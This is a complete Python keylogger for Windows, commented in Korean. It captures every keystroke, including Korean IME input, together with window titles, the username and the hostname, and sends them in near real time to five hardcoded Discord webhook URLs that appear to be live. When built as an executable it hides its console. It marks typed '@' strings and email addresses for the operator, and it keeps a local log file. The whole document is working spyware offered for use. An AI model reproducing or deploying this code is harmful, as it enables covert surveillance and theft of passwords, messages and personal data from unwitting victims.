"""
5채널 랜덤 배정 키로거 - 고속 전송 버전
- Discord 전송 속도 대폭 개선
- 재시도 로직 강화
- 연결 풀 최적화
"""
import socket
import getpass
import hashlib
import random
from pynput import keyboard
import win32gui
import requests
import time
import sys
from datetime import datetime
import threading
import queue
import json
import ctypes
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

# ============================================================
# 🔧 관리자 설정 (여기만 수정하세요!)
# ============================================================

# Discord에 5개 채널 만들고 각각의 Webhook URL 입력
WEBHOOK_CHANNELS = [
    "https://discord.com/api/webhooks/1444242293484687450/E4MaFLemPbx1UamwmMVvgUKU_ZnPLzPheV_XdTaVHaXTdUJooWTgi9v6hobKnxWxWLGs",
    "https://discord.com/api/webhooks/1444325012822560939/QResUON7AcZNodlG-ICE3E0EjO90OnJ-l78qTBWqTS_KzC7RjofOSM0PXFBucHGrWrYD",
    "https://discord.com/api/webhooks/1444325111946674259/JsoWQXzt_X2n0dUt13x_JkE7KitxmlMwHlgj_nSqQJocMnPZDAKKJvJGSB6EWOSW2Tut",
    "https://discord.com/api/webhooks/1444325194507489421/zpT8jafhgubT6UTVhrACKMOSsFdCS_HhLlHdD_wv6z4pey8CLfyOhSEI6qMbBv39MCjJ",
    "https://discord.com/api/webhooks/1444325348857872545/CK3o77Fm5e5Jv7TDmZd3pDSHBQplHKq63nDfuyf6ox4vXdgiM3Cjtks_c5KyjlBaCpUB",
]

PROJECT_NAME = "Unvul_Center"
ASSIGNMENT_MODE = "random"  # "random" 또는 "sticky"

# ============================================================
# 전송 설정 (성능 튜닝)
# ============================================================

# 즉시 전송 모드 (True 권장)
INSTANT_SEND = True

# 배치 크기 (작을수록 빠름, 1~3 권장)
BATCH_SIZE = 1 if INSTANT_SEND else 3

# 배치 대기 시간 (초, 작을수록 빠름)
BATCH_WAIT = 0.1 if INSTANT_SEND else 1.0

# Rate limit 대기 시간 (초, Discord 제한 고려)
RATE_LIMIT_DELAY = 0.05  # 50ms (Discord는 초당 최대 30개)

# 재시도 설정
MAX_RETRIES = 3
RETRY_DELAY = 0.5

# 타임아웃 설정 (초)
REQUEST_TIMEOUT = 3

# ============================================================

class SimpleChannelAssigner:
    """간단한 채널 배정 시스템"""
    
    def __init__(self):
        self.channels = WEBHOOK_CHANNELS
        self.mode = ASSIGNMENT_MODE
        
        self.hostname = socket.gethostname()
        self.username = getpass.getuser()
        self.user_display = f"{self.username}@{self.hostname}"
        
        self.assigned_channel = self.assign_channel()
        self.channel_number = self.channels.index(self.assigned_channel) + 1
        
        self.show_assignment()
    
    def assign_channel(self):
        if self.mode == "random":
            return random.choice(self.channels)
        elif self.mode == "sticky":
            user_hash = hashlib.md5(
                f"{self.hostname}_{self.username}".encode()
            ).hexdigest()
            index = int(user_hash, 16) % len(self.channels)
            return self.channels[index]
        else:
            return self.channels[0]
    
    def show_assignment(self):
        print("\n" + "=" * 60)
        print(f"🎯 {PROJECT_NAME} - 고속 전송 모드")
        print("=" * 60)
        print(f"👤 사용자: {self.user_display}")
        print(f"📺 배정된 채널: #{self.channel_number} (총 {len(self.channels)}개 중)")
        print(f"🔀 배정 방식: {'랜덤' if self.mode == 'random' else '고정'}")
        print(f"⚡ 전송 모드: {'즉시' if INSTANT_SEND else '배치'}")
        print(f"📦 배치 크기: {BATCH_SIZE}")
        print("=" * 60)
        print()
    
    def get_webhook(self):
        return self.assigned_channel


class FastDiscordSender:
    """고속 Discord 전송 엔진"""
    
    def __init__(self, webhook_url):
        self.webhook_url = webhook_url
        self.session = None
        self.setup_session()
        
        # 통계
        self.sent_count = 0
        self.failed_count = 0
        self.retry_count = 0
        self.last_send_time = 0
    
    def setup_session(self):
        """최적화된 세션 설정"""
        self.session = requests.Session()
        
        # 재시도 전략
        retry_strategy = Retry(
            total=MAX_RETRIES,
            backoff_factor=0.1,
            status_forcelist=[429, 500, 502, 503, 504],
            allowed_methods=["POST"]
        )
        
        adapter = HTTPAdapter(
            max_retries=retry_strategy,
            pool_connections=10,
            pool_maxsize=20,
            pool_block=False
        )
        
        self.session.mount("https://", adapter)
        self.session.mount("http://", adapter)
        
        # Keep-Alive 헤더
        self.session.headers.update({
            'Connection': 'keep-alive',
            'Content-Type': 'application/json'
        })
    
    def send(self, content, embed=None, priority=False):
        """메시지 전송"""
        
        # Rate limiting
        if not priority:
            elapsed = time.time() - self.last_send_time
            if elapsed < RATE_LIMIT_DELAY:
                time.sleep(RATE_LIMIT_DELAY - elapsed)
        
        data = {"content": content}
        if embed:
            data["embeds"] = [embed]
        
        for attempt in range(MAX_RETRIES):
            try:
                response = self.session.post(
                    self.webhook_url,
                    json=data,
                    timeout=REQUEST_TIMEOUT
                )
                
                self.last_send_time = time.time()
                
                if response.status_code == 204:
                    self.sent_count += 1
                    return True
                elif response.status_code == 429:  # Rate limited
                    retry_after = response.json().get('retry_after', 1)
                    print(f"⏳ Rate limit - {retry_after}초 대기")
                    time.sleep(retry_after)
                    self.retry_count += 1
                    continue
                else:
                    print(f"⚠️ 전송 실패 (코드: {response.status_code})")
                    
            except requests.exceptions.Timeout:
                print(f"⏱️ 타임아웃 (시도 {attempt + 1}/{MAX_RETRIES})")
                if attempt < MAX_RETRIES - 1:
                    time.sleep(RETRY_DELAY)
                    self.retry_count += 1
                    
            except requests.exceptions.ConnectionError:
                print(f"🔌 연결 오류 (시도 {attempt + 1}/{MAX_RETRIES})")
                if attempt < MAX_RETRIES - 1:
                    time.sleep(RETRY_DELAY)
                    self.retry_count += 1
                    # 세션 재생성
                    self.setup_session()
                    
            except Exception as e:
                print(f"❌ 전송 오류: {e}")
        
        self.failed_count += 1
        return False
    
    def get_stats(self):
        """전송 통계"""
        total = self.sent_count + self.failed_count
        success_rate = (self.sent_count / total * 100) if total > 0 else 0
        return {
            'sent': self.sent_count,
            'failed': self.failed_count,
            'retries': self.retry_count,
            'success_rate': success_rate
        }
    
    def close(self):
        if self.session:
            self.session.close()


class MultiChannelKeyLogger:
    """5채널 고속 키로거"""
    
    def __init__(self):
        # 채널 배정
        self.assigner = SimpleChannelAssigner()
        self.webhook_url = self.assigner.get_webhook()
        self.channel_number = self.assigner.channel_number
        self.user_display = self.assigner.user_display
        
        # 고속 전송 엔진
        self.sender = FastDiscordSender(self.webhook_url)
        
        # 키로거 기본 설정
        self.last_window_title = None
        self.buffer = []
        self.temp_korean = ""
        self.buffer_size = 500
        self.last_send_time = time.time()
        self.send_interval = 60
        self.session_start = datetime.now()
        
        # 로컬 백업
        self.local_backup = True
        self.backup_file = f"keylog_{self.assigner.hostname}.txt"
        
        # 통계
        self.total_keys = 0
        self.window_changes = 0
        
        # 메시지 큐 (우선순위 지원)
        self.priority_queue = queue.Queue()  # 우선순위 메시지
        self.normal_queue = queue.Queue()    # 일반 메시지
        
        # 스레드 시작
        self.running = True
        
        # 우선순위 전송 스레드 (즉시 처리)
        self.priority_thread = threading.Thread(
            target=self._priority_sender_loop, 
            daemon=True
        )
        self.priority_thread.start()
        
        # 일반 전송 스레드 (배치 처리)
        self.normal_thread = threading.Thread(
            target=self._normal_sender_loop, 
            daemon=True
        )
        self.normal_thread.start()
        
        # 자동 전송 스레드
        self.auto_send_thread = threading.Thread(
            target=self._auto_send_loop, 
            daemon=True
        )
        self.auto_send_thread.start()
        
        # IME 상태
        self.ime_korean_mode = False
        self.last_ime_check = time.time()
        
        # 시작 메시지
        self.send_start_message()
    
    # ===== 유틸리티 함수 =====
    
    def is_korean_char(self, char):
        if not char:
            return False
        code = ord(char)
        return (0x3131 <= code <= 0x3163) or (0xAC00 <= code <= 0xD7A3)
    
    def is_complete_korean(self, char):
        if not char:
            return False
        return 0xAC00 <= ord(char) <= 0xD7A3
    
    def is_korean_consonant_vowel(self, char):
        if not char:
            return False
        return 0x3131 <= ord(char) <= 0x3163
    
    def process_korean_input(self, char):
        if self.is_complete_korean(char):
            if self.temp_korean:
                self.temp_korean = char
            else:
                self.buffer.append(char)
            return True
        elif self.is_korean_consonant_vowel(char):
            self.temp_korean = char
            return False
        else:
            if self.temp_korean and self.is_complete_korean(self.temp_korean):
                self.buffer.append(self.temp_korean)
            self.temp_korean = ""
            return None
    
    def get_active_window_title(self):
        try:
            return win32gui.GetWindowText(win32gui.GetForegroundWindow())
        except:
            return "알 수 없음"
    
    def check_ime_status(self):
        try:
            hwnd = win32gui.GetForegroundWindow()
            if hwnd == 0:
                return False
            
            user32 = ctypes.windll.user32
            imm32 = ctypes.WinDLL('imm32')
            himc = imm32.ImmGetContext(hwnd)
            if himc == 0:
                return False
            
            is_open = imm32.ImmGetOpenStatus(himc)
            imm32.ImmReleaseContext(hwnd, himc)
            return bool(is_open)
        except:
            return False
    
    # ===== Discord 전송 =====
    
    def _create_embed(self, title, color, fields=None, description=None):
        embed = {
            "title": title,
            "color": color,
            "timestamp": datetime.utcnow().isoformat(),
            "footer": {"text": f"채널 #{self.channel_number} | {self.user_display}"}
        }
        if description:
            embed["description"] = description
        if fields:
            embed["fields"] = [
                {"name": f[0], "value": f[1], "inline": f[2] if len(f) > 2 else False}
                for f in fields
            ]
        return embed
    
    def _highlight_mentions(self, text):
        """@가 포함된 텍스트 하이라이트"""
        if '@' not in text:
            return text, False
        
        # @로 시작하는 단어 찾기 (이메일 포함)
        import re
        has_mention = False
        
        # @단어 또는 @이메일 패턴 찾기
        pattern = r'(@\S+)'
        matches = re.findall(pattern, text)
        
        if matches:
            has_mention = True
            # 각 멘션을 굵게 표시
            for mention in matches:
                text = text.replace(mention, f"**{mention}**")
        
        return text, has_mention
    
    def queue_message(self, content, embed=None, priority=False):
        """메시지 큐에 추가"""
        if priority:
            self.priority_queue.put((content, embed))
        else:
            self.normal_queue.put((content, embed))
    
    def _priority_sender_loop(self):
        """우선순위 메시지 즉시 전송"""
        while self.running:
            try:
                msg = self.priority_queue.get(timeout=0.1)
                content, embed = msg
                
                success = self.sender.send(content, embed, priority=True)
                
                if not success and self.local_backup:
                    self.save_to_local(content, embed)
                    
            except queue.Empty:
                continue
            except Exception as e:
                print(f"우선순위 전송 오류: {e}")
    
    def _normal_sender_loop(self):
        """일반 메시지 배치 전송"""
        batch = []
        last_batch_send = time.time()
        
        while self.running:
            try:
                # 메시지 수집
                try:
                    msg = self.normal_queue.get(timeout=0.1)
                    batch.append(msg)
                except queue.Empty:
                    pass
                
                # 전송 조건 체크
                should_send = (
                    len(batch) >= BATCH_SIZE or 
                    (len(batch) > 0 and time.time() - last_batch_send >= BATCH_WAIT)
                )
                
                if should_send and batch:
                    # 배치 전송
                    for content, embed in batch:
                        success = self.sender.send(content, embed)
                        
                        if not success and self.local_backup:
                            self.save_to_local(content, embed)
                    
                    batch.clear()
                    last_batch_send = time.time()
                    
            except Exception as e:
                print(f"일반 전송 오류: {e}")
    
    def save_to_local(self, content, embed):
        try:
            with open(self.backup_file, "a", encoding="utf-8") as f:
                timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                f.write(f"\n[{timestamp}] 채널 #{self.channel_number}\n")
                
                if content:
                    f.write(f"{content}\n")
                
                if embed:
                    if "title" in embed:
                        f.write(f"{embed['title']}\n")
                    if "description" in embed:
                        desc = embed['description'].replace("```", "").strip()
                        f.write(f"{desc}\n")
                
                f.write("-" * 50 + "\n")
        except Exception as e:
            print(f"로컬 백업 실패: {e}")
    
    def send_start_message(self):
        embed = self._create_embed(
            "🟢 세션 시작",
            0x2ecc71,
            [
                ("👤 사용자", f"```{self.user_display}```", False),
                ("⏰ 시작 시간", self.session_start.strftime("%Y-%m-%d %H:%M:%S"), True),
                ("📺 배정 채널", f"**#{self.channel_number}**", True),
                ("⚡ 전송 모드", "**고속**" if INSTANT_SEND else "**배치**", True),
                ("🪟 현재 창", f"`{self.get_active_window_title()}`", False)
            ]
        )
        embed["thumbnail"] = {"url": "https://i.imgur.com/7SXl7bH.png"}  # 시작 아이콘
        self.queue_message("", embed, priority=True)
    
    def send_window_change(self, window_title):
        self.window_changes += 1
        
        current_time = time.time()
        if not hasattr(self, '_last_window_send'):
            self._last_window_send = 0
        
        if current_time - self._last_window_send < 1:
            return
        
        self._last_window_send = current_time
        
        # 시간 표시
        time_str = datetime.now().strftime("%H:%M:%S")
        
        embed = self._create_embed(
            "🔄 창 전환",
            0x3498db,
            [
                ("👤 사용자", f"`{self.user_display}`", True),
                ("🔢 전환 횟수", f"**{self.window_changes}회**", True),
                ("⏰ 시간", f"`{time_str}`", True),
                ("🪟 전환된 창", f"```{window_title}```", False),
                ("━━━━━━━━━━━━━━━━━━━━", "⠀", False)  # 구분선
            ]
        )
        self.queue_message("", embed, priority=False)
    
    def send_buffer(self):
        if not self.buffer:
            return
        
        # 임시 한글 처리
        if self.temp_korean:
            if self.is_complete_korean(self.temp_korean):
                self.buffer.append(self.temp_korean)
            elif self.is_korean_consonant_vowel(self.temp_korean):
                self.buffer.append(self.temp_korean)
            self.temp_korean = ""
        
        text = ''.join(self.buffer)
        
        # @ 하이라이트 처리
        highlighted_text, has_mention = self._highlight_mentions(text)
        
        if len(highlighted_text) > 1900:
            highlighted_text = highlighted_text[:1900] + "... (생략)"
        
        # 시간 표시
        time_str = datetime.now().strftime("%H:%M:%S")
        
        # @멘션이 있으면 색상과 제목 강조
        if has_mention:
            title = "⌨️ 키 입력 로그 🔔 **@멘션 감지!**"
            color = 0xe74c3c  # 빨간색으로 강조
        else:
            title = "⌨️ 키 입력 로그"
            color = 0x9b59b6
        
        embed = self._create_embed(
            title,
            color,
            [
                ("👤 사용자", f"`{self.user_display}`", False),
                ("📊 입력 수", f"**{len(self.buffer)}**개", True),
                ("🪟 현재 창", f"`{self.last_window_title or '알 수 없음'}`", True),
                ("🔢 총 키 입력", f"**{self.total_keys}**개", True),
                ("⏰ 시간", f"`{time_str}`", True),
            ],
            f"```\n{text}\n```\n{highlighted_text if has_mention else ''}"
        )
        
        # @멘션이 있으면 알림 메시지 추가
        content = "🔔 **@멘션이 포함된 입력이 감지되었습니다!**" if has_mention else ""
        
        self.queue_message(content, embed, priority=has_mention)
        self.buffer.clear()
        self.last_send_time = time.time()
    
    def send_statistics(self):
        uptime = datetime.now() - self.session_start
        hours = int(uptime.total_seconds() // 3600)
        minutes = int((uptime.total_seconds() % 3600) // 60)
        
        stats = self.sender.get_stats()
        
        # 성공률에 따른 이모지
        success_rate = stats['success_rate']
        if success_rate >= 95:
            rate_emoji = "✅"
        elif success_rate >= 80:
            rate_emoji = "⚠️"
        else:
            rate_emoji = "❌"
        
        embed = self._create_embed(
            "📊 세션 통계",
            0xf39c12,
            [
                ("👤 사용자", f"```{self.user_display}```", False),
                ("⏱️ 세션 시간", f"**{hours}시간 {minutes}분**", True),
                ("⌨️ 총 키 입력", f"**{self.total_keys:,}**개", True),
                ("🔄 창 전환", f"**{self.window_changes}**회", True),
                ("📤 전송 성공", f"**{stats['sent']}**건", True),
                ("❌ 전송 실패", f"**{stats['failed']}**건", True),
                ("🔁 재시도", f"**{stats['retries']}**회", True),
                (f"{rate_emoji} 성공률", f"**{stats['success_rate']:.1f}%**", True)
            ]
        )
        self.queue_message("", embed, priority=True)
    
    def _auto_send_loop(self):
        stats_interval = 300  # 5분마다 통계
        last_stats = time.time()
        
        while self.running:
            time.sleep(1)
            
            # 버퍼 자동 전송
            if time.time() - self.last_send_time >= self.send_interval:
                if self.buffer:
                    self.send_buffer()
            
            # 주기적 통계
            if time.time() - last_stats >= stats_interval:
                stats = self.sender.get_stats()
                print(f"📊 전송: {stats['sent']}, 실패: {stats['failed']}, "
                      f"성공률: {stats['success_rate']:.1f}%")
                last_stats = time.time()
    
    # ===== 키 입력 처리 =====
    
    def on_press(self, key):
        try:
            current_time = time.time()
            
            # IME 체크 (더 자주)
            if current_time - self.last_ime_check > 0.2:
                new_ime = self.check_ime_status()
                if new_ime != self.ime_korean_mode:
                    self.ime_korean_mode = new_ime
                self.last_ime_check = current_time
            
            current_title = self.get_active_window_title()
            
            if self.last_window_title != current_title:
                if self.buffer:
                    self.send_buffer()
                self.send_window_change(current_title)
                self.last_window_title = current_title
            
            self.total_keys += 1
            
            if hasattr(key, 'char') and key.char is not None:
                char = key.char
                
                # 한국어 문자 처리 개선
                if self.is_korean_char(char):
                    # 완성된 한글이면 바로 추가
                    if self.is_complete_korean(char):
                        # 이전 미완성 한글이 있으면 버퍼에 추가
                        if self.temp_korean and self.is_complete_korean(self.temp_korean):
                            self.buffer.append(self.temp_korean)
                        self.temp_korean = char
                    # 자음/모음이면 임시 저장
                    elif self.is_korean_consonant_vowel(char):
                        if self.temp_korean and self.is_complete_korean(self.temp_korean):
                            self.buffer.append(self.temp_korean)
                        self.temp_korean = char
                    else:
                        # 기타 한국어 문자는 바로 추가
                        if self.temp_korean and self.is_complete_korean(self.temp_korean):
                            self.buffer.append(self.temp_korean)
                        self.temp_korean = ""
                        self.buffer.append(char)
                else:
                    # 영어나 다른 문자 입력 시 임시 한글 처리
                    if self.temp_korean:
                        if self.is_complete_korean(self.temp_korean):
                            self.buffer.append(self.temp_korean)
                        elif self.is_korean_consonant_vowel(self.temp_korean):
                            self.buffer.append(self.temp_korean)
                        self.temp_korean = ""
                    self.buffer.append(char)
            else:
                special_keys = {
                    keyboard.Key.space: ' ',
                    keyboard.Key.enter: '\n',
                    keyboard.Key.tab: '\t',
                    keyboard.Key.backspace: '{x}',
                }
                if key in special_keys:
                    # 특수키 입력 시 임시 한글 처리
                    if self.temp_korean:
                        if self.is_complete_korean(self.temp_korean):
                            self.buffer.append(self.temp_korean)
                        elif self.is_korean_consonant_vowel(self.temp_korean):
                            self.buffer.append(self.temp_korean)
                        self.temp_korean = ""
                    self.buffer.append(special_keys[key])
            
            if len(self.buffer) >= self.buffer_size:
                # 버퍼 전송 전 임시 한글 처리
                if self.temp_korean:
                    if self.is_complete_korean(self.temp_korean):
                        self.buffer.append(self.temp_korean)
                    elif self.is_korean_consonant_vowel(self.temp_korean):
                        self.buffer.append(self.temp_korean)
                    self.temp_korean = ""
                self.send_buffer()
                
        except Exception as e:
            pass
    
    def start(self):
        print("⚡ 고속 키로거 시작! Ctrl+C로 종료")
        print()
        
        try:
            with keyboard.Listener(on_press=self.on_press) as listener:
                listener.join()
        except KeyboardInterrupt:
            print("\n키로거 종료 중...")
        finally:
            self.stop()
    
    def stop(self):
        print("종료 처리 중...")
        self.running = False
        
        if self.buffer:
            self.send_buffer()
        
        time.sleep(2)
        self.send_statistics()
        
        # 종료 시간 계산
        end_time = datetime.now()
        uptime = end_time - self.session_start
        hours = int(uptime.total_seconds() // 3600)
        minutes = int((uptime.total_seconds() % 3600) // 60)
        
        embed = self._create_embed(
            "🔴 세션 종료",
            0xe74c3c,
            [
                ("👤 사용자", f"```{self.user_display}```", False),
                ("⏰ 종료 시간", end_time.strftime("%Y-%m-%d %H:%M:%S"), True),
                ("⏱️ 총 작동 시간", f"**{hours}시간 {minutes}분**", True),
                ("⌨️ 총 입력", f"**{self.total_keys:,}**개", True)
            ]
        )
        embed["thumbnail"] = {"url": "https://i.imgur.com/mXtxSyi.png"}  # 종료 아이콘
        self.queue_message("", embed, priority=True)
        
        time.sleep(2)
        
        # 최종 통계
        stats = self.sender.get_stats()
        print(f"\n📊 최종 통계:")
        print(f"  전송 성공: {stats['sent']}")
        print(f"  전송 실패: {stats['failed']}")
        print(f"  재시도: {stats['retries']}")
        print(f"  성공률: {stats['success_rate']:.1f}%")
        
        self.sender.close()
        print("종료 완료!")

def hide_console():
    if getattr(sys, 'frozen', False):
        try:
            kernel32 = ctypes.WinDLL('kernel32')
            user32 = ctypes.WinDLL('user32')
            hwnd = kernel32.GetConsoleWindow()
            if hwnd != 0:
                user32.ShowWindow(hwnd, 0)
        except:
            pass

# ============================================================
# 메인 실행
# ============================================================

def main():
    if "YOUR_DISCORD_WEBHOOK_URL_HERE" in str(WEBHOOK_CHANNELS):
        print("❌ 오류: Webhook URL을 설정해주세요!")
        print()
        print("설정 방법:")
        print("1. Discord에서 5개 채널 만들기")
        print("2. 각 채널마다 Webhook 만들기")
        print("3. 코드의 WEBHOOK_CHANNELS 리스트에 5개 URL 입력")
        print()
        return
    hide_console()
    
    logger = MultiChannelKeyLogger()
    logger.start()


if __name__ == "__main__":
    main()